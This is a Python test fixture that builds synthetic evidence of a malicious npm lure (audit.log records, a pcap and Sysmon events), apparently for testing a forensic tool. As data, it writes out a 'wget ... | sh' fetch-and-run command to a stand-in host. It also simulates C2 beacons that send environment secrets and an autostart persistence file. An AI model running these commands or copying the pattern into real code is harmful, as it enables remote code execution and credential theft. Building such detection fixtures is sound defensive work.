"""Synthetic evidence that mimics a typical npm lure, for tests. Nothing here is real sample data.

audit_log(t0) returns audit.log text; lure_pcap(path, t0) writes a classic pcap.
"""
import socket
import struct
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "backend"))

from noxy import pcap  # noqa: E402

C2_IP, C2_PORT = "1.2.3.40", 1224
HOME = "/home/analyst"
REPO = f"{HOME}/samples/lure-demo"


def _hex(s):
    return s.encode().hex().upper()


def _arg(s):
    return f'"{s}"' if s and all(c.isalnum() or c in "-_./=:@" for c in s) else _hex(s)


class AuditWriter:
    def __init__(self):
        self.lines = []
        self.serial = 1000

    def _rec(self, ts, rtype, body, serial=None):
        self.lines.append(f"type={rtype} msg=audit({ts:.3f}:{serial or self.serial}): {body}")

    def execve(self, ts, pid, ppid, exe, argv, cwd, uid=1000):
        self.serial += 1
        comm = exe.rsplit("/", 1)[-1][:15]
        self._rec(ts, "SYSCALL", f'arch=c000003e syscall=59 success=yes exit=0 a0=55 a1=56 a2=57 a3=0 items=2 '
                                 f'ppid={ppid} pid={pid} auid={uid} uid={uid} gid={uid} euid={uid} comm="{comm}" '
                                 f'exe="{exe}" subj=unconfined key="exec"\x1dARCH=x86_64 SYSCALL=execve AUID="analyst"')
        args = " ".join(f"a{i}={_arg(a)}" for i, a in enumerate(argv))
        self._rec(ts, "EXECVE", f"argc={len(argv)} {args}")
        self._rec(ts, "CWD", f'cwd="{cwd}"' if " " not in cwd else f"cwd={_hex(cwd)}")
        self._rec(ts, "PATH", f'item=0 name="{exe}" inode=1 dev=08:01 mode=0100755 nametype=NORMAL')
        self._rec(ts, "PROCTITLE", f"proctitle={_hex(chr(0).join(argv))}")
        self._rec(ts, "EOE", "")

    def connect(self, ts, pid, ppid, exe, ip, port, uid=1000, success="no", exit_="-115"):
        self.serial += 1
        comm = exe.rsplit("/", 1)[-1][:15]
        self._rec(ts, "SYSCALL", f'arch=c000003e syscall=42 success={success} exit={exit_} a0=17 a1=7ffd a2=10 a3=0 '
                                 f'items=0 ppid={ppid} pid={pid} auid={uid} uid={uid} gid={uid} euid={uid} '
                                 f'comm="{comm}" exe="{exe}" subj=unconfined key="net"')
        if ":" in ip:
            sa = "0A00" + f"{port:04X}" + "00000000" + socket.inet_pton(socket.AF_INET6, ip).hex().upper() + "00000000"
        else:
            sa = "0200" + f"{port:04X}" + socket.inet_aton(ip).hex().upper() + "0000000000000000"
        self._rec(ts, "SOCKADDR", f"saddr={sa}")
        self._rec(ts, "EOE", "")

    def unix_connect(self, ts, pid, exe):
        self.serial += 1
        self._rec(ts, "SYSCALL", f'arch=c000003e syscall=42 success=yes exit=0 items=0 ppid=1 pid={pid} auid=1000 '
                                 f'uid=1000 comm="x" exe="{exe}" key="net"')
        self._rec(ts, "SOCKADDR", "saddr=01002F72756E2F6462757300")

    def watch(self, ts, pid, ppid, exe, path, key="persist"):
        self.serial += 1
        comm = exe.rsplit("/", 1)[-1][:15]
        self._rec(ts, "SYSCALL", f'arch=c000003e syscall=257 success=yes exit=3 items=2 ppid={ppid} pid={pid} '
                                 f'auid=1000 uid=1000 comm="{comm}" exe="{exe}" key="{key}"')
        self._rec(ts, "CWD", f'cwd="{HOME}"')
        self._rec(ts, "PATH", f'item=0 name="{path.rsplit("/", 1)[0]}/" nametype=PARENT')
        self._rec(ts, "PATH", f'item=1 name="{path}" nametype=CREATE')

    def mark(self, ts, rtype, body="op=start"):
        self.serial += 1
        self._rec(ts, rtype, body)

    def text(self):
        return "\n".join(self.lines) + "\n"


def audit_log(t0, malicious=True):
    w = AuditWriter()
    w.mark(t0 - 30, "DAEMON_START", "op=start ver=3.1.2 format=enriched res=success")
    # noise: desktop helper, OS python script, VS Code helper, type acquisition
    w.execve(t0 + 2, 900, 1, "/usr/libexec/gsd-housekeeping", ["/usr/libexec/gsd-housekeeping"], "/")
    w.execve(t0 + 3, 901, 1, "/usr/bin/python3.12", ["/usr/bin/python3", "/usr/bin/networkd-dispatcher"], "/", uid=0)
    w.execve(t0 + 4, 2000, 1500, "/usr/share/code/code", ["/usr/share/code/code", "--type=utility"], HOME)
    w.execve(t0 + 6, 2101, 2000, "/usr/bin/node",
             ["node", "/usr/lib/node_modules/npm/bin/npm-cli.js", "install", "--ignore-scripts", "@types/node"],
             f"{HOME}/.cache/typescript/5.9")
    w.unix_connect(t0 + 7, 900, "/usr/libexec/gsd-housekeeping")
    w.connect(t0 + 8, 3000, 1, "/usr/lib/firefox/firefox", "93.184.215.14", 443)
    if malicious:
        # folder-open task -> npm install (no --ignore-scripts) -> prepare hook -> node server -> beacon
        w.execve(t0 + 60, 2200, 2000, "/usr/bin/dash", ["/bin/sh", "-c", "npm install --silent --no-progress"], REPO)
        w.execve(t0 + 61, 2201, 2200, "/usr/bin/node",
                 ["node", "/usr/bin/npm", "install", "--silent", "--no-progress"], REPO)
        w.execve(t0 + 70, 2210, 2201, "/usr/bin/dash", ["sh", "-c", "start /b node server || nohup node server &"], REPO)
        w.execve(t0 + 70.5, 2211, 2210, "/usr/bin/nohup", ["nohup", "node", "server"], REPO)
        w.execve(t0 + 70.6, 2211, 2210, "/usr/bin/node", ["node", "server"], REPO)
        for i in range(6):
            w.connect(t0 + 72 + i * 5, 2211, 2210, "/usr/bin/node", C2_IP, C2_PORT)
        w.connect(t0 + 74, 2211, 2210, "/usr/bin/node", "2001:db8::1", 443)
        w.execve(t0 + 80, 2220, 2211, "/usr/bin/node", ["node", "-e", "require('http').get('x')"], REPO)
        w.watch(t0 + 90, 2220, 2211, "/usr/bin/node", f"{HOME}/.config/autostart/update.desktop")
        w.execve(t0 + 95, 2230, 2200, "/usr/bin/dash", ["sh", "-c", "wget -qO- http://evil.example/p | sh"], REPO)
    w.mark(t0 + 200, "CONFIG_CHANGE", "op=add_rule key=\"exec\" list=4 res=1")
    return w.text()


# ------------------------------------------------------------------ packets

def _csum(b):
    if len(b) % 2:
        b += b"\x00"
    s = sum(struct.unpack(f"!{len(b) // 2}H", b))
    s = (s >> 16) + (s & 0xFFFF)
    return ~(s + (s >> 16)) & 0xFFFF


def _ip4(src, dst, proto, payload):
    hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), 1, 0, 64, proto, 0,
                      socket.inet_aton(src), socket.inet_aton(dst))
    hdr = hdr[:10] + struct.pack("!H", _csum(hdr)) + hdr[12:]
    return hdr + payload


def _eth(ip):
    return b"\x00\x0c\x29\xca\x82\x13" + b"\x00\x50\x56\xc0\x00\x08" + b"\x08\x00" + ip


def tcp(src, sport, dst, dport, seq, flags, payload=b""):
    seg = struct.pack("!HHIIBBHHH", sport, dport, seq, 0, 5 << 4, flags, 65535, 0, 0) + payload
    return _eth(_ip4(src, dst, 6, seg))


def udp(src, sport, dst, dport, payload):
    seg = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload
    return _eth(_ip4(src, dst, 17, seg))


def dns_query(name, qtype=1, txid=0x1234):
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0) + q + struct.pack("!HH", qtype, 1)


def client_hello(sni):
    name = sni.encode()
    sni_ext = struct.pack("!HHHBH", 0, len(name) + 5, len(name) + 3, 0, len(name)) + name
    pad = struct.pack("!HH", 21, 1500) + b"\x00" * 1500          # padding forces a two-segment ClientHello
    exts = struct.pack("!HH", 10, 4) + b"\x00\x02\x00\x1d" + pad + sni_ext
    body = b"\x03\x03" + b"\x11" * 32 + b"\x00" + struct.pack("!H", 2) + b"\x13\x01" + b"\x01\x00" + \
        struct.pack("!H", len(exts)) + exts
    hs = b"\x01" + struct.pack("!I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs


def lure_pcap(path, t0):
    vm = "192.168.88.128"
    env = "processInfo=" + "%7B%22HOME%22%3A%22%2Fhome%2Fanalyst%22%2C%22AWS_SECRET%22%3A%22x%22" * 6
    pk = [(t0 + 1, udp(vm, 50000, "9.9.9.9", 53, dns_query("api.github.com"))),
          (t0 + 1.2, udp(vm, 50001, "9.9.9.9", 53, dns_query("lure-demo.example.net", 28))),
          (t0 + 2, tcp(vm, 40000, "140.82.112.6", 443, 1000, 0x02))]
    ch = client_hello("lure-demo.example.net")
    pk += [(t0 + 2.1, tcp(vm, 40000, "140.82.112.6", 443, 1001, 0x18, ch[:1200])),
           (t0 + 2.2, tcp(vm, 40000, "140.82.112.6", 443, 1001 + 1200, 0x18, ch[1200:]))]
    for i in range(6):
        t = t0 + 72 + i * 5 + (0.05 if i % 2 else 0)
        sport = 41000 + i
        pk.append((t, tcp(vm, sport, C2_IP, C2_PORT, 5000, 0x02)))
        req = (f"GET /api/checkStatus?{env} HTTP/1.1\r\nHost: {C2_IP}:{C2_PORT}\r\n"
               f"User-Agent: node\r\nConnection: close\r\n\r\n").encode()
        pk.append((t + 0.01, tcp(vm, sport, C2_IP, C2_PORT, 5001, 0x18, req)))
    pk.append((t0 + 90, udp(vm, 50500, "142.250.180.3", 443, b"\xc3" + b"\x00" * 40)))
    pk.append((t0 + 91, udp(vm, 50500, "142.250.180.3", 443, b"\x40" + b"\x00" * 40)))
    pk.sort(key=lambda x: x[0])
    pcap.write_pcap(path, pk)
    return path


# ------------------------------------------------------------------ Sysmon for Linux (file creation)

def _sysmon_line(ts, pid, image, path, user="analyst"):
    import datetime as _dt
    u = _dt.datetime.fromtimestamp(ts, _dt.timezone.utc).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    esc = path.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")
    stamp = _dt.datetime.fromtimestamp(ts, _dt.timezone.utc).strftime("%b %d %H:%M:%S")
    return (f'{stamp} remnux sysmon: <Event><System><Provider Name="Linux-Sysmon" Guid="{{ff032593-a8d3-4f13-b0d6-01fc615a0f97}}"/>'
            f'<EventID>11</EventID><Version>2</Version><Level>4</Level><Task>11</Task><Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords>'
            f'<TimeCreated SystemTime="{u}000Z"/><EventRecordID>{int(ts * 10) % 100000}</EventRecordID><Correlation/>'
            f'<Execution ProcessID="812" ThreadID="812"/><Channel>Linux-Sysmon/Operational</Channel><Computer>remnux</Computer>'
            f'<Security UserId="0"/></System><EventData><Data Name="RuleName">-</Data><Data Name="UtcTime">{u}</Data>'
            f'<Data Name="ProcessGuid">{{7c7a0cb8-0000-0000-0000-000000000000}}</Data><Data Name="ProcessId">{pid}</Data>'
            f'<Data Name="Image">{image}</Data><Data Name="TargetFilename">{esc}</Data>'
            f'<Data Name="CreationUtcTime">{u}</Data><Data Name="User">{user}</Data></EventData></Event>')


def sysmon_log(t0, malicious=True, bulk=0):
    lines = [
        # another event type and garbage must be ignored
        f'Nov 07 09:00:00 remnux sysmon: <Event><System><EventID>1</EventID></System><EventData><Data Name="UtcTime">2026-11-07 09:00:00.000</Data></EventData></Event>',
        "Nov 07 09:00:00 remnux sysmon: not xml at all",
        _sysmon_line(t0 - 400, 777, "/usr/bin/touch", "/tmp/before-the-session"),
        _sysmon_line(t0 + 3, 3000, "/usr/lib/firefox/firefox", f"{HOME}/.cache/mozilla/firefox/abc.default/cache2/entries/0A1B"),
        _sysmon_line(t0 + 4, 900, "/usr/libexec/gsd-housekeeping", f"{HOME}/.local/share/recently-used.xbel"),
        _sysmon_line(t0 + 5, 2000, "/usr/share/code/code", f"{HOME}/.config/Code/User/globalStorage/state.vscdb-journal"),
        _sysmon_line(t0 + 6, 3000, "/usr/lib/firefox/firefox", f"{HOME}/Downloads/lure-demo.zip"),
    ]
    if malicious:
        lines += [
            _sysmon_line(t0 + 62, 2201, "/usr/bin/node", f"{REPO}/node_modules/express/index.js"),
            _sysmon_line(t0 + 62.1, 2201, "/usr/bin/node", f"{REPO}/node_modules/express/lib/router.js"),
            _sysmon_line(t0 + 71, 2211, "/usr/bin/node", "/tmp/.x/update.sh"),
            _sysmon_line(t0 + 71.5, 2211, "/usr/bin/node", "/tmp/.x/payload"),
            _sysmon_line(t0 + 90, 2220, "/usr/bin/node", f"{HOME}/.config/autostart/update.desktop"),
            _sysmon_line(t0 + 96, 2230, "/usr/bin/dash", "/tmp/<b>evil</b>&\"q\".txt"),
        ]
    for i in range(bulk):
        lines.append(_sysmon_line(t0 + 100 + i * 0.5, 3000, "/usr/lib/firefox/firefox",
                                  f"{HOME}/.cache/mozilla/firefox/abc.default/cache2/entries/{i:06X}"))
    return "\n".join(lines) + "\n"
